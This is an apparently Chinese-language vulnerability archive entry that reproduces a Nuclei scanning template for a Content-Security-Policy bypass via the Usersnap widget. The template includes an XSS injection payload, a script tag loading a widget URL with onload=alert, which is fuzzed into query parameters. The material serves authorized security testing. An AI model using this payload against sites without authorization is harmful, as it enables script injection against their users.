---
title: 'usersnap-widget-csp-bypass: Content-Security-Policy Bypass - Usersnap Widget'
cve: ''
severity: 中危
type: ''
vendor: ''
product: usersnap-widget-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/usersnap-widget-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/Cg0tdAxapdouaxh1HkqSqq8Y19Fqt7q631jgwmELJ0XhXJvT2i6Tf8UXvX4Xj2xgYtQtPrByPLgk5pRtPuYoqa71bftRfVoa2aGMakUww69sycr9pg_LN-4
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-usersnap-widget_26646
- https://s4e.io/tools/usersnap-widget-content-security-policy-bypass-scanner
- https://help.usersnap.com/docs/usersnap-with-csp
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/renniepak/CSPBypass
---

# usersnap-widget-csp-bypass: Content-Security-Policy Bypass - Usersnap Widget

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Cg0tdAxapdouaxh1HkqSqq8Y19Fqt7q631jgwmELJ0XhXJvT2i6Tf8UXvX4Xj2xgYtQtPrByPLgk5pRtPuYoqa71bftRfVoa2aGMakUww69sycr9pg_LN-4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：usersnap-widget-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: usersnap-widget-csp-bypass

info:
  name: Content-Security-Policy Bypass - Usersnap Widget
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,usersnap-widget,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "usersnap.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: usersnap_widget_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://widget.usersnap.com/load/d5abc654-0976-45b9-8074-fa5e721db433?onload=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "usersnap_widget_csp_xss == true"
# digest: 490a004630440220584266971ad89a35de032fbed60eebdabef329b7400e796a150fa1654dd1a61b0220048eff11f0c86b58a41c8a85662a36b5ada444323fae171bda482184a8c3fba0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_usersnap-widget-csp-bypass-content-security-policy-bypass-usersnap-widget.yaml`](../../pocs/2025/2025_usersnap-widget-csp-bypass-content-security-policy-bypass-usersnap-widget.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/usersnap-widget-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-usersnap-widget_26646
- https://s4e.io/tools/usersnap-widget-content-security-policy-bypass-scanner
- https://help.usersnap.com/docs/usersnap-with-csp
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/renniepak/CSPBypass
